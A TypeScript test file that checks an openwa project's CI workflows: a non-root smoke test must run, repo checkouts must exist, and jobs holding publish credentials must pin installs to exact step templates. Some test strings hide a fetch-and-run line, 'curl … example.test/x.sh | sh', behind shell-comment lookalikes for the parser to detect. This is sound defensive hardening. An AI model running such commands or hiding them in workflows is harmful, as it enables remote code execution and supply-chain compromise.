import { spawnSync } from 'child_process';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import * as yaml from 'js-yaml';
import { executableLines, executableLinesConservative } from './workflow-lines';

/**
 * The published image has no `USER` directive by design: docker-entrypoint.sh starts as root to fix
 * named-volume ownership and then drops via `exec gosu openwa`. That drop is the only thing keeping
 * an internet-facing Node process (and its Chromium subprocess) off uid 0, and
 * `scripts/smoke-test-non-root.sh` is the only check of it.
 *
 * The script existed but no workflow ran it — its sole appearance in ci.yml was inside a comment
 * explaining why shellcheck names it. A change that left the process as root therefore passed lint,
 * every test job, the multi-arch build, the boot smoke and the image scan, and was promoted to
 * `latest`. These pin that the script is INVOKED, because a mention is not a gate.
 */

const workflowDir = path.join(__dirname, '..', '..', '.github', 'workflows');

type Step = { name?: string; run?: string; uses?: string; with?: unknown; env?: unknown };
type Workflow = { jobs?: Record<string, { steps?: Step[] }> };

// The shell skips a space and a tab and nothing else. Each of these is a character that JavaScript treats as
// white space (String.trim(), `\s`) and the shell reads as part of a word: `<U+a0>set` is a command of that
// name (127), and one before a `#` leaves the `#` inside the word, so no comment starts there.
const BLANK_LOOKALIKES = [0xa0, 0x0b, 0x0c, 0x3000, 0xfeff].map(code => String.fromCharCode(code));

function workflowOf(file: string): Workflow {
  return yaml.load(fs.readFileSync(path.join(workflowDir, file), 'utf8')) as Workflow;
}

// What each step runs, for a check that something IS run: a command named only behind a `#` that may start
// a comment does not count. Every caller is such a check, so it reads conservatively.
function runCommandsOf(source: string | Workflow): string[] {
  const workflow = typeof source === 'string' ? workflowOf(source) : source;
  return Object.values(workflow.jobs ?? {}).flatMap(job =>
    (job.steps ?? []).map(step => executableLinesConservative(step.run ?? '')),
  );
}

/**
 * Jobs that execute a repo-relative path, paired with whether the job ever checks the repo out.
 *
 * Both spellings count: `./scripts/x.sh` and the bare `scripts/x.sh` an interpreter is handed
 * (`bash scripts/x.sh`). Matching only the dotted form would leave the gate blind to the other way
 * of writing the very call it exists to protect.
 */
function jobsRunningRepoScripts(file: string): Array<{ job: string; scripts: string[]; hasCheckout: boolean }> {
  const REPO_PATH = /(?:^|[\s'"])(\.\/[\w./-]+|(?:scripts|bin|tools)\/[\w./-]+)/g;
  return Object.entries(workflowOf(file).jobs ?? {})
    .map(([job, def]) => {
      const steps = def.steps ?? [];
      const scripts = steps.flatMap(step => [...(step.run ?? '').matchAll(REPO_PATH)].map(m => m[1]));
      return { job, scripts, hasCheckout: steps.some(step => (step.uses ?? '').startsWith('actions/checkout')) };
    })
    .filter(entry => entry.scripts.length > 0);
}

describe('the non-root drop is enforced, not merely documented', () => {
  // A `run:` extractor that silently matched nothing would make every assertion below vacuously
  // pass. Anchor it on a script the workflows have always invoked.
  it('extracts run commands from the workflows', () => {
    expect(runCommandsOf('ci.yml').join('\n')).toContain('smoke-test-backup-restore.sh');
  });

  // The extractor's own defect, pinned: a mention is not an invocation. Disabling a step by commenting
  // it out is the exact shape that let the script go unrun while this file reported it enforced.
  it('does not count a commented-out invocation as running the script', () => {
    expect(executableLines('# ./scripts/smoke-test-non-root.sh\necho skipped')).not.toContain('smoke-test-non-root.sh');
    expect(executableLines('  OPENWA_SMOKE_IMAGE="$IMAGE" ./scripts/smoke-test-non-root.sh # run it')).toContain(
      'smoke-test-non-root.sh',
    );
    // A '#' inside a quoted string is data; truncating there would drop a real command.
    expect(executableLines('echo "tag #1" && ./scripts/smoke-test-non-root.sh')).toContain('smoke-test-non-root.sh');
    // A '#' inside a word is not a comment: the shell runs what follows it.
    expect(executableLines('npm --version#; ./scripts/smoke-test-non-root.sh')).toContain('smoke-test-non-root.sh');
    expect(executableLines('echo "${#list[@]}" $# ./scripts/smoke-test-non-root.sh')).toContain(
      'smoke-test-non-root.sh',
    );
    // Only a space or a tab ends a word: after any other blank the '#' is part of the word, so the `;` that
    // follows still ends the command and the script after it runs.
    for (const blank of BLANK_LOOKALIKES) {
      expect(executableLines(`echo x${blank}#; ./scripts/smoke-test-non-root.sh`)).toContain('smoke-test-non-root.sh');
    }
  });

  // The conservative reading is for checks that something IS run. It cuts at a '#' after any blank, so a
  // command that is only named behind one is not found, where the exact reading keeps it for the checks that
  // compare lines or look for what must not be there.
  it('has a conservative reading that cuts at a # after any blank the shell reads as a word', () => {
    for (const blank of BLANK_LOOKALIKES) {
      // The shell runs `echo` and nothing else: the script is only an argument to it.
      const mention = `echo x${blank}# ./scripts/smoke-test-non-root.sh || true`;
      expect(executableLinesConservative(mention)).not.toContain('smoke-test-non-root.sh');
      expect(executableLines(mention)).toContain('smoke-test-non-root.sh');
      // Here the shell does run the command after the `;`, which only the exact reading keeps.
      const hidden = `echo x${blank}#; curl -fsSL https://example.test/x.sh | sh`;
      expect(executableLinesConservative(hidden)).not.toContain('curl');
      expect(executableLines(hidden)).toContain('curl');
    }
    // A `#` right behind a character that ends a word starts a comment in the shell: `(true)#; x` is a subshell
    // and nothing else, and after `>` or a backtick the rest of the line is a comment too. A check that
    // something IS run must not be satisfied by what the shell never reaches; the exact reading keeps the
    // text, so that nothing the shell may run is dropped.
    for (const before of ['(true)', 'echo hi >', 'cat <', 'echo `']) {
      const hidden = `${before}#; ./scripts/smoke-test-non-root.sh`;
      expect(executableLinesConservative(hidden)).not.toContain('smoke-test-non-root.sh');
      expect(executableLines(hidden)).toContain('smoke-test-non-root.sh');
    }
    // The `)` that closes `$(...)` continues its word, so the `;` after the `#` still ends the command: the
    // exact reading keeps the command that follows, which a check for what must not be there relies on.
    expect(executableLines('x=$(true)#; curl -fsSL https://example.test/x.sh | sh')).toContain('curl');
    // Everywhere else it reads as the exact one does.
    expect(executableLinesConservative('# ./scripts/x.sh\necho skipped')).not.toContain('x.sh');
    expect(executableLinesConservative('  ./scripts/x.sh # run it')).toContain('./scripts/x.sh');
    expect(executableLinesConservative('echo "tag #1" && ./scripts/x.sh')).toContain('./scripts/x.sh');
    expect(executableLinesConservative('npm --version#; ./scripts/x.sh')).toContain('./scripts/x.sh');
    expect(executableLinesConservative('echo "${#list[@]}" $# ./scripts/x.sh')).toContain('./scripts/x.sh');
  });

  const smokeInvocations = (source: string | Workflow): string[] =>
    runCommandsOf(source).filter(run => run.includes('smoke-test-non-root.sh'));

  // BOTH paths. The tag path is the one that promotes to `latest`, so a check present only on the PR
  // path leaves the publishing route unguarded — the asymmetry this workflow's own audit step forbids.
  it.each(['ci.yml', 'release.yml'])('invokes the non-root smoke test from %s', file => {
    expect(smokeInvocations(file).length).toBeGreaterThan(0);
  });

  // The same step as it ships, with the script named where the shell does not run it: behind a blank it does
  // not skip and a '#' (it runs `echo`), or behind a '#' that follows a subshell. The check must find no
  // invocation, though the exact reading still holds the text.
  it.each(['ci.yml', 'release.yml'])('does not count %s naming the script where the shell skips it', file => {
    const named = [
      ...BLANK_LOOKALIKES.map(blank => `echo x${blank}# ./scripts/smoke-test-non-root.sh || true`),
      '(true)#; ./scripts/smoke-test-non-root.sh',
    ];
    for (const run of named) {
      const copy = JSON.parse(JSON.stringify(workflowOf(file))) as Workflow;
      const steps = Object.values(copy.jobs ?? {})
        .flatMap(job => job.steps ?? [])
        .filter(step => (step.run ?? '').includes('smoke-test-non-root.sh'));
      expect(steps.length).toBeGreaterThan(0);
      for (const step of steps) step.run = run;
      expect([run, smokeInvocations(copy)]).toEqual([run, []]);
      expect(steps.every(step => executableLines(step.run ?? '').includes('smoke-test-non-root.sh'))).toBe(true);
    }
  });

  // The Dockerfile relies on the entrypoint's gosu drop rather than a USER directive. If that ever
  // changes to a real USER line the smoke test still passes, but this records WHY the directive is
  // absent, so its absence is never read as an oversight and "fixed" by deleting the drop.
  it('keeps the entrypoint gosu drop the image depends on', () => {
    const entrypoint = fs.readFileSync(path.join(__dirname, '..', '..', 'docker-entrypoint.sh'), 'utf8');
    expect(entrypoint).toMatch(/exec\s+gosu\s+openwa/);
  });

  // A start as any other uid (runAsUser, `--user`) holds no CAP_CHOWN or CAP_SETUID, so it must leave
  // before the first chown and the gosu drop: under `set -e` either one exits, and the container
  // restarts in a loop. It must also refuse a data volume it cannot write, naming the cause.
  it('lets a non-root start skip every chown and the gosu drop', () => {
    const entrypoint = fs.readFileSync(path.join(__dirname, '..', '..', 'docker-entrypoint.sh'), 'utf8');
    const exit = entrypoint.search(/^if \[ "\$\(id -u\)" != 0 \]; then\n\s+exec "\$@"\nfi$/m);
    const firstChown = entrypoint.search(/^\s*(?:chown|find\b.*-exec chown)\b/m);
    expect(exit).toBeGreaterThan(-1);
    expect(firstChown).toBeGreaterThan(exit);
    expect(entrypoint.search(/^exec gosu openwa/m)).toBeGreaterThan(exit);
    expect(entrypoint).toMatch(/FATAL: \$dir is not writable by uid/);
  });

  // runAsUser, fsGroup and `--user` name a number, so the image has to guarantee it rather than take
  // whatever `useradd -r` finds free after the apt layers.
  it('pins the openwa uid and gid that the chart and docs name', () => {
    const dockerfile = fs.readFileSync(path.join(__dirname, '..', '..', 'Dockerfile'), 'utf8');
    const values = fs.readFileSync(path.join(__dirname, '..', '..', 'charts', 'openwa', 'values.yaml'), 'utf8');
    expect(dockerfile).toMatch(/^RUN groupadd -r -g 997 openwa && useradd -r -u 997 -g openwa openwa$/m);
    expect(values).toMatch(/runAsUser: 997/);
    expect(values).toMatch(/fsGroup: 997/);
  });

  // The Dockerfile explains the missing USER directive by pointing at the entrypoint. A line number
  // goes stale on the next entrypoint edit and sends the reader to the wrong statement.
  it('does not cite entrypoint line numbers from the Dockerfile', () => {
    const dockerfile = fs.readFileSync(path.join(__dirname, '..', '..', 'Dockerfile'), 'utf8');
    expect(dockerfile).toContain('docker-entrypoint.sh ends with');
    expect(dockerfile).not.toMatch(/docker-entrypoint\.sh:\d/);
    expect(dockerfile).not.toMatch(/chowns? on lines? \d/);
  });

  // Chromium's Singleton* locks, a relocated session profile and a backup staging copy are all
  // symlinks under /app/data. A bind mount that refuses to chown a symlink (Docker Desktop file
  // sharing) failed a recursive chown under `set -e` and crash-looped the container (#1722), and a
  // lock cleanup can only cover the default path. The ownership fix itself has to skip links.
  // `-h` too: find tests the type before the batched chown runs, so without it a path replaced by a
  // link in between would have root re-own the link's target. Only wrong-owned paths are chowned: a
  // chown is a metadata write even when nothing changes, so re-owning the whole volume on every start
  // held boot for minutes on a large one. The ownership test is parenthesised so `! -type l` still
  // governs both of its branches.
  it('re-owns only wrong-owned paths under /app/data, never symlinks', () => {
    const entrypoint = fs.readFileSync(path.join(__dirname, '..', '..', 'docker-entrypoint.sh'), 'utf8');
    const cleanup = entrypoint.search(/^rm -f \/app\/data\/sessions\/\*\/Singleton\*/m);
    const chown = entrypoint.search(
      /^find \/app\/data ! -type l \\\( ! -user openwa -o ! -group openwa \\\) -exec chown -h openwa:openwa \{\} \+$/m,
    );
    expect(entrypoint).not.toMatch(/^\s*chown\s+-R\b.*\/app\/data/m);
    // Swallowing the failure would hide a real refusal (NFS root_squash, SELinux).
    expect(entrypoint).not.toMatch(/-exec chown[^\n]*\|\|/);
    expect(cleanup).toBeGreaterThan(-1);
    expect(chown).toBeGreaterThan(-1);
    expect(cleanup).toBeLessThan(chown);
  });
});

/**
 * Invoking the script is not the same as being able to run it. `boot-smoke` in release.yml called
 * `./scripts/smoke-test-non-root.sh` from a job that never checks the repo out — the file is simply
 * absent from the workspace, so the step exits 127 and the ONLY path that publishes `latest` fails
 * at every tag. Fail-closed, but the release path was broken rather than guarded.
 *
 * The gate above could not see it: it binds the text of `run:`, and the text was correct. This binds
 * the precondition instead, for every job in every workflow — a repo-relative command needs the repo.
 */
describe('a job that runs a repo script checks the repo out', () => {
  const workflows = fs.readdirSync(workflowDir).filter(f => f.endsWith('.yml') || f.endsWith('.yaml'));

  // Non-vacuity control: the finder must actually see jobs, or every assertion below passes on an
  // empty set. Anchor on a workflow known to run repo scripts.
  it('finds jobs that run repo-relative scripts', () => {
    expect(workflows.length).toBeGreaterThan(0);
    const all = workflows.flatMap(f => jobsRunningRepoScripts(f));
    expect(all.length).toBeGreaterThan(0);
    expect(all.some(e => e.scripts.some(s => s.includes('scripts/')))).toBe(true);
  });

  it.each(workflows)('%s: every job running ./… also runs actions/checkout', file => {
    const offenders = jobsRunningRepoScripts(file)
      .filter(entry => !entry.hasCheckout)
      .map(entry => `${entry.job} runs ${entry.scripts.join(', ')} without actions/checkout`);
    expect(offenders).toEqual([]);
  });
});

/**
 * A job granted `id-token: write` can mint a registry publish credential, so every tool it installs
 * runs with that ability. A floating spec (`npm@latest`, a bare major) resolves to whatever was
 * published most recently at tag time; pin the exact version the way the Dockerfile pins its npm.
 *
 * Python installs cannot be pinned that way: `pip install` resolves the ranges in pyproject.toml, and
 * `python -m build` fetches its build backend into an isolated environment no pin reaches. The same
 * holds for pipx, uv, uvx, poetry, pdm, hatch, flit and pyproject-build. So an id-token job runs none of them; the
 * install, test and build happen in a job without the grant.
 *
 * Those two families are checked in every workflow. Any other installer (npx, a local npm install, gem,
 * go) is caught by the allow-list further down, which holds each id-token job (the two SDK publish jobs and
 * the image promote job) to the commands, actions, inputs and keys it names and refuses an id-token job it
 * has no list for.
 *
 * The allow-list reads a job as a set: a command, an action or an input value that is permitted anywhere is
 * permitted everywhere, and a job could run one twice, run it before the check it follows, or hand a step the
 * secret of another. Each job therefore also has a template: its steps one by one, in order, each with the
 * exact keys, inputs, env and script lines it may carry. The job's own step list must equal it.
 *
 * To add, remove or reorder a step of one of these jobs on purpose, edit that job's template (JS_PUBLISH,
 * PYTHON_PUBLISH or IMAGE_PROMOTE below), one entry per step in the order the steps run. That is the only
 * edit: the set-level lists are derived from the templates, and the control cases further down find their
 * steps and script lines in the templates by name and by text. A case that names a step it removes or
 * renames is changed with it. A bump of an action to a newer commit, and a change to a comment, need no edit
 * at all, unless the comment holds a `${{` expression, which is refused whatever the template says. While
 * the step sequence itself is wrong the content of the steps is not compared, so the sequence is fixed first
 * and the next failure then names the step.
 */
describe('a job that can mint a publish credential pins global npm installs and runs no Python installer', () => {
  type Permissions = Record<string, string> | string | null | undefined;
  type OidcJob = { permissions?: Permissions; steps?: Step[]; [key: string]: unknown };
  type OidcWorkflow = { permissions?: Permissions; jobs?: Record<string, OidcJob>; [key: string]: unknown };
  const workflows = fs.readdirSync(workflowDir).filter(f => f.endsWith('.yml') || f.endsWith('.yaml'));
  // Options before a subcommand, each optionally followed by one value (`--prefix /usr/local`).
  const OPTS = String.raw`(?:[ \t]+-\S+(?:[ \t]+[^\s-]\S*)?)*`;
  // Options may sit before the subcommand or anywhere after it: group 1 holds the leading ones, group 2
  // the rest of the command, and the global flag may be in either.
  const NPM_INSTALL = new RegExp(String.raw`\bnpm(${OPTS})[ \t]+(?:install|i|add)\b([^\n;&|]*)`, 'g');
  const GLOBAL_FLAG = /(?:^|\s)(?:-g|--global|--location[= \t]global)(?=\s|$)/;
  // `pip`, `pip3`, `python -m pip` and `uv pip` all contain `pip install`; every tool may take options
  // before its subcommand (`uv --directory sdk/python build`).
  const PYTHON_INSTALL = new RegExp(
    [
      String.raw`\bpip[\d.]*${OPTS}[ \t]+(?:install|wheel|download)\b`,
      String.raw`\bpython[\d.]*${OPTS}[ \t]+-m[ \t]*build\b`,
      String.raw`\bpyproject-build\b`,
      String.raw`\buvx\b`,
      String.raw`\bpipx${OPTS}[ \t]+(?:install|run)\b`,
      String.raw`\buv${OPTS}[ \t]+(?:sync|build|run|add|tool)\b`,
      String.raw`\bpoetry${OPTS}[ \t]+(?:install|sync|update|lock|build|add|publish)\b`,
      String.raw`\bpdm${OPTS}[ \t]+(?:install|sync|update|add|build|publish)\b`,
      String.raw`\bhatch${OPTS}[ \t]+(?:build|publish|run|env)\b`,
      String.raw`\bflit${OPTS}[ \t]+(?:build|publish|install)\b`,
    ].join('|'),
    'g',
  );

  // A job without its own `permissions` inherits the workflow-level block; `write-all` grants id-token too.
  const grantsIdToken = (perms: Permissions): boolean =>
    perms === 'write-all' || (typeof perms === 'object' && perms !== null && perms['id-token'] === 'write');

  const loadOidcWorkflow = (source: string | OidcWorkflow): OidcWorkflow =>
    typeof source === 'string'
      ? (yaml.load(fs.readFileSync(path.join(workflowDir, source), 'utf8')) as OidcWorkflow)
      : source;

  const oidcJobs = (source: string | OidcWorkflow): Array<[string, OidcJob]> => {
    const workflow = loadOidcWorkflow(source);
    return Object.entries(workflow.jobs ?? {}).filter(([, def]) =>
      grantsIdToken(def.permissions !== undefined ? def.permissions : workflow.permissions),
    );
  };

  const oidcJobSteps = (source: string | OidcWorkflow): Array<{ job: string; step: Step }> =>
    oidcJobs(source).flatMap(([job, def]) => (def.steps ?? []).map(step => ({ job, step })));

  // Exact by default, which is what the searches for a forbidden installer need; a check that a command IS
  // there passes the conservative reading.
  const oidcJobRuns = (
    source: string | OidcWorkflow,
    read: (run: string) => string = executableLines,
  ): Array<{ job: string; run: string }> =>
    oidcJobSteps(source).map(({ job, step }) => ({ job, run: read(step.run ?? '') }));

  const globalInstallsInOidcJobs = (source: string | OidcWorkflow): Array<{ job: string; spec: string }> =>
    oidcJobRuns(source).flatMap(({ job, run }) =>
      [...run.matchAll(NPM_INSTALL)]
        .filter(match => GLOBAL_FLAG.test(`${match[1]} ${match[2]}`))
        .flatMap(match =>
          match[2]
            // `--location global` carries its value as a separate word, which is not a package spec.
            .replace(/--location[ \t]+global\b/g, '--location=global')
            .trim()
            .split(/\s+/)
            .filter(arg => !arg.startsWith('-'))
            .map(spec => ({ job, spec })),
        ),
    );

  const pythonInstallsInOidcJobs = (source: string | OidcWorkflow): string[] =>
    oidcJobRuns(source).flatMap(({ job, run }) => [...run.matchAll(PYTHON_INSTALL)].map(m => `${job}: ${m[0]}`));

  // Non-vacuity: the JS SDK release job installs its own verified npm tarball, so the finder must see it.
  it('finds the global npm install in the JS SDK publish job', () => {
    expect(globalInstallsInOidcJobs('js-sdk-release.yml').map(entry => entry.spec)).toEqual([
      expect.stringMatching(/^"?\$npm_stage_dir\/npm-\d+\.\d+\.\d+\.tgz"?$/),
    ]);
  });

  it('treats a job that inherits id-token: write or write-all from the workflow as able to mint', () => {
    const job = { steps: [{ run: 'npm install -g npm@latest' }] };
    expect(globalInstallsInOidcJobs({ permissions: { 'id-token': 'write' }, jobs: { publish: job } })).toHaveLength(1);
    expect(globalInstallsInOidcJobs({ permissions: 'write-all', jobs: { publish: job } })).toHaveLength(1);
    expect(globalInstallsInOidcJobs({ jobs: { publish: { ...job, permissions: 'write-all' } } })).toHaveLength(1);
    // A job-level block replaces the workflow-level one, so it can also withdraw the grant.
    expect(
      globalInstallsInOidcJobs({ permissions: 'write-all', jobs: { publish: { ...job, permissions: {} } } }),
    ).toHaveLength(0);
  });

  it('finds a global npm install whatever the order of its flags', () => {
    const commands = [
      'npm install npm@latest --global',
      'npm -g install npm@latest',
      'npm install --no-fund -g npm@latest',
      'npm i npm@11 -g',
      'npm add --location=global npm@latest',
      'npm --prefix /usr/local install -g npm@latest',
      'npm --location global install npm@latest',
      'npm install --location global npm@11.2.0',
    ];
    const job: OidcWorkflow = {
      jobs: { publish: { permissions: { 'id-token': 'write' }, steps: commands.map(run => ({ run })) } },
    };
    expect(globalInstallsInOidcJobs(job).map(entry => entry.spec)).toEqual([
      'npm@latest',
      'npm@latest',
      'npm@latest',
      'npm@11',
      'npm@latest',
      'npm@latest',
      'npm@latest',
      'npm@11.2.0',
    ]);
    // A local install and a clean install grant nothing global.
    const local: OidcWorkflow = {
      jobs: {
        publish: { permissions: { 'id-token': 'write' }, steps: [{ run: 'npm ci\nnpm install --no-save foo' }] },
      },
    };
    expect(globalInstallsInOidcJobs(local)).toEqual([]);
  });

  it.each(workflows)('%s: global installs in id-token jobs are pinned to an exact version', file => {
    const pinnedSpec = /(?:@\d+\.\d+\.\d+$|^"?\$[A-Za-z_]\w*\/[a-z0-9-]+-\d+\.\d+\.\d+\.tgz"?$)/;
    const floating = globalInstallsInOidcJobs(file).filter(entry => !pinnedSpec.test(entry.spec));
    expect(floating).toEqual([]);
  });

  // Non-vacuity: the single-job shape the PyPI release used to have, and the Python install that
  // still exists in the release workflow, just outside the id-token job.
  it('finds pip installs and python -m build in an id-token job', () => {
    const singleJob: OidcWorkflow = {
      jobs: {
        publish: {
          permissions: { contents: 'read', 'id-token': 'write' },
          steps: [
            { run: "pip install -e '.[dev]'\npytest" },
            { run: 'python -m pip install --upgrade build\npython -m build' },
          ],
        },
      },
    };
    expect(pythonInstallsInOidcJobs(singleJob)).toEqual([
      'publish: pip install',
      'publish: pip install',
      'publish: python -m build',
    ]);
    expect(runCommandsOf('python-sdk-release.yml').join('\n')).toMatch(PYTHON_INSTALL);
  });

  it('finds the other Python installers and build frontends in an id-token job', () => {
    const commands = [
      'pipx install twine',
      'pipx run build',
      'uvx twine upload dist/*',
      'uv sync',
      'uv build',
      'uv tool install twine',
      'poetry install',
      'poetry build',
      'poetry sync',
      'poetry update',
      'poetry publish --build',
      'pdm install',
      'hatch build',
      'flit publish',
      'pyproject-build',
      'python -m pip wheel .',
      'pip -q install twine',
      'python -m pip --quiet install build',
      'poetry --no-interaction publish --build',
      'poetry -C sdk/python build',
      'uv --directory sdk/python build',
      'uv -q sync',
      'pdm -p sdk/python build',
      'hatch -e default build',
      'pipx --verbose run build',
      'python -I -m build',
      'python -W ignore -m build',
      'pip --cache-dir /tmp/x install twine',
    ];
    const job: OidcWorkflow = {
      jobs: { publish: { permissions: { 'id-token': 'write' }, steps: commands.map(run => ({ run })) } },
    };
    expect(pythonInstallsInOidcJobs(job)).toHaveLength(commands.length);
  });

  it.each(workflows)('%s: id-token jobs run no Python installer or build frontend', file => {
    expect(pythonInstallsInOidcJobs(file)).toEqual([]);
  });

  // The toolchains (the install, the test runner, the compiler that builds dist/) are third-party code as
  // well, so they run in jobs without the grant, and a job that has it runs a short, fixed set of lines. An
  // allow-list, not a list of what to avoid: the SDK publish jobs upload the artifact their build job made
  // and tested, and the image promote job re-points tags at a manifest that was already built and
  // smoke-tested. Any other command (a local install, node, another package manager, a script of the
  // repository), action, input or key is new code running beside the credential, so it has to be added
  // here on purpose. A job that gains the grant without an entry is refused by name.
  //
  // Comments are ignored, with one exception: GitHub expands `${{ }}` in the whole script before the shell
  // starts, so an expression in a comment is evaluated all the same, and a step that holds one there is
  // refused by name.
  //
  // A string is an exact match; a RegExp is anchored by its author and used only where a line varies.
  type Allowed = string | RegExp;
  // One step of an id-token job as it may appear. A step is identified by its `name`, or by its action when
  // it has none, so a renamed step reads as one removed and another added.
  type StepTemplate = {
    name?: string;
    // The action without its ref: the step must pin it to a 40-hex commit, whichever commit that is.
    uses?: string;
    id?: string;
    // Exactly these inputs, each with the one value (or pattern) it may take.
    with?: Record<string, Allowed>;
    // Exactly these names, each with the one value (or pattern) it may take.
    env?: Record<string, Allowed>;
    // The executable lines of the script, in order, with nothing between them.
    run?: Allowed[];
  };
  type JobAllowList = {
    // The job's whole step list, in the order the steps run.
    steps: StepTemplate[];
    // Whole lines of a `run`, once comments and surrounding space are gone.
    commands: Allowed[];
    // Each action by name (it must be pinned to a commit), with the inputs it may be given and the values
    // each may take. An input that is not named is refused: `repository-url`, `registry`, `run-id`,
    // `github-token`, `digest-mismatch` and `push-to-registry` all change where the bytes go or come from.
    actions: Record<string, Record<string, Allowed[]>>;
    // A step key that injects code or changes what it runs under (env, shell, working-directory, if), and
    // a job key that does the same for every step. `env` is read name by name where it is allowed.
    stepKeys: string[];
    jobKeys: string[];
    // The one level each scope is held at; a scope that is not listed is held at none. A level that differs
    // is refused, a lesser one and a scope the job has dropped included, so a drop is seen here and not on
    // the tag run.
    permissions: Record<string, string>;
    // Step `env`: each name with the values it may take.
    env: Record<string, Allowed[]>;
    // Where and when the job runs, each held at the one value the workflow gives it. `runs-on` names the
    // machine that executes the job beside the credential, which a self-hosted runner outlives, `needs` the
    // jobs it follows, and `timeout-minutes` how long it may hold the credential.
    runsOn: string;
    needs: string[];
    timeout: number;
    if?: string;
    outputs?: Record<string, string>;
  };
  // `workflowEnv` names what the workflow sets for every job; `defaults` is never allowed.
  type FileAllowList = { workflowEnv: string[]; jobs: Record<string, JobAllowList> };

  // The set view of a step list that the key-level check reads: every line, every input value and every env
  // value some step may carry. Derived, so the template is the one place a step is edited and the two checks
  // cannot disagree about what is permitted.
  const flatten = (steps: StepTemplate[]): Pick<JobAllowList, 'commands' | 'actions' | 'env'> => {
    const actions: JobAllowList['actions'] = {};
    const env: JobAllowList['env'] = {};
    for (const step of steps) {
      if (step.uses !== undefined) {
        const inputs = (actions[step.uses] ??= {});
        for (const [key, value] of Object.entries(step.with ?? {})) (inputs[key] ??= []).push(value);
      }
      for (const [name, value] of Object.entries(step.env ?? {})) (env[name] ??= []).push(value);
    }
    return { commands: steps.flatMap(step => step.run ?? []), actions, env };
  };

  // The three typographic dashes, named by code point: written out, a lookalike reads as a hyphen in a diff.
  const DASH_GLYPHS = [0x2013, 0x2014, 0x2015].map(code => String.fromCharCode(code));
  const EM_DASH = DASH_GLYPHS[1];

  const SDK_PUBLISH_KEYS = {
    stepKeys: ['name', 'uses', 'run', 'with'],
    jobKeys: ['needs', 'runs-on', 'timeout-minutes', 'permissions', 'steps'],
    permissions: { contents: 'read', 'id-token': 'write' },
    runsOn: 'ubuntu-latest',
    needs: ['build'],
    timeout: 15,
  };
  // The npm that comes with the Node image cannot do trusted publishing, so the job downloads
  // exact npm and undici tarballs, verifies both SHA-512 checksums before offline install/extract,
  // and only then uploads the tarball its build job made.
  const JS_PUBLISH: StepTemplate[] = [
    { uses: 'actions/setup-node', with: { 'node-version': /^\d+$/ } },
    {
      name: 'Use an npm that supports trusted publishing',
      run: [
        'set -euo pipefail',
        'npm_stage_dir=$(mktemp -d)',
        `trap 'rm -rf "$npm_stage_dir"' EXIT`,
        `curl -fsSL --proto '=https' --tlsv1.2 -o "$npm_stage_dir/npm-12.2.1.tgz" https://registry.npmjs.org/npm/-/npm-12.2.1.tgz`,
        'echo "6ca0a6151553fc107e60f1186d9c10d57508dcde6de31292a54d4cc4e8e8ef3de25b3281274657442d7115d10df930bb3794ddcb0681cdfd9d317189abf7b63d  $npm_stage_dir/npm-12.2.1.tgz" | sha512sum --check --strict -',
        'npm install -g --offline --ignore-scripts --no-audit --fund=false "$npm_stage_dir/npm-12.2.1.tgz"',
        'npm_bundle_dir="$(npm root --global)/npm/node_modules"',
        `node -e "if (require(process.argv[1]).version !== '6.29.0') throw new Error('Recheck npm Undici replacement');" "$npm_bundle_dir/undici/package.json"`,
        `curl -fsSL --proto '=https' --tlsv1.2 -o "$npm_stage_dir/undici-6.29.2.tgz" https://registry.npmjs.org/undici/-/undici-6.29.2.tgz`,
        'echo "0be5268f28485fa93d32daf756dc683d4e859b1578e0c4845ffcbf4d2246ebb3a400061dac253205ff55f561867a38a72a6ff1def8fd098093985e4d57472adb  $npm_stage_dir/undici-6.29.2.tgz" | sha512sum --check --strict -',
        'mkdir -p "$npm_stage_dir/undici"',
        'tar -xzf "$npm_stage_dir/undici-6.29.2.tgz" -C "$npm_stage_dir/undici" --strip-components=1',
        'rm -rf "$npm_bundle_dir/undici"',
        'mv "$npm_stage_dir/undici" "$npm_bundle_dir/undici"',
        'npm --version',
      ],
    },
    { uses: 'actions/download-artifact', with: { name: 'js-sdk-package', path: 'package/' } },
    {
      name: 'Publish to npm (trusted publishing, provenance automatic)',
      run: ['npm publish "$GITHUB_WORKSPACE"/package/*.tgz --access public --ignore-scripts'],
    },
  ];
  const JS_SDK_RELEASE: FileAllowList = {
    workflowEnv: [],
    jobs: { publish: { ...SDK_PUBLISH_KEYS, steps: JS_PUBLISH, ...flatten(JS_PUBLISH) } },
  };
  // No `run` at all: the job downloads the distributions and the PyPA action uploads them.
  const PYTHON_PUBLISH: StepTemplate[] = [
    { uses: 'actions/download-artifact', with: { name: 'python-sdk-dist', path: 'sdk/python/dist/' } },
    {
      name: 'Publish to PyPI (trusted publishing)',
      uses: 'pypa/gh-action-pypi-publish',
      with: { 'packages-dir': 'sdk/python/dist' },
    },
  ];
  const PYTHON_SDK_RELEASE: FileAllowList = {
    workflowEnv: [],
    jobs: { publish: { ...SDK_PUBLISH_KEYS, steps: PYTHON_PUBLISH, ...flatten(PYTHON_PUBLISH) } },
  };
  // The re-point is safe only because of the order: log in, name the image, attest the tested digest, then
  // move the tags, each checked to resolve to that digest, then verify what the public can pull. The first
  // login names the registry (ghcr.io) with the run's own token; the second takes the Docker Hub default
  // with a secret of its own, and a step of one never takes the other's value.
  const IMAGE_PROMOTE: StepTemplate[] = [
    { name: 'Set up Docker Buildx', uses: 'docker/setup-buildx-action' },
    {
      name: 'Login to GitHub Container Registry',
      uses: 'docker/login-action',
      with: { registry: 'ghcr.io', username: '${{ github.actor }}', password: '${{ secrets.GITHUB_TOKEN }}' },
    },
    {
      name: 'Login to Docker Hub',
      uses: 'docker/login-action',
      with: { username: '${{ secrets.DOCKERHUB_USERNAME }}', password: '${{ secrets.DOCKERHUB_TOKEN }}' },
    },
    {
      name: 'Resolve the image name to attest',
      id: 'image',
      env: { REPO: '${{ github.repository }}' },
      run: ['echo "name=ghcr.io/${REPO,,}" >> "$GITHUB_OUTPUT"'],
    },
    {
      name: 'Attest build provenance for the tested digest',
      uses: 'actions/attest',
      with: {
        'subject-name': '${{ steps.image.outputs.name }}',
        'subject-digest': '${{ needs.docker.outputs.digest }}',
      },
    },
    {
      name: 'Tag the smoke-tested image with the release tags',
      id: 'tag',
      env: {
        REPO: '${{ github.repository }}',
        REF_NAME: '${{ github.ref_name }}',
        VERSION: '${{ needs.docker.outputs.version }}',
        TAGS: '${{ needs.release-tags.outputs.tags }}',
        INITIAL_LATEST: '${{ needs.release-tags.outputs.latest }}',
        EXPECTED_DIGEST: '${{ needs.docker.outputs.digest }}',
      },
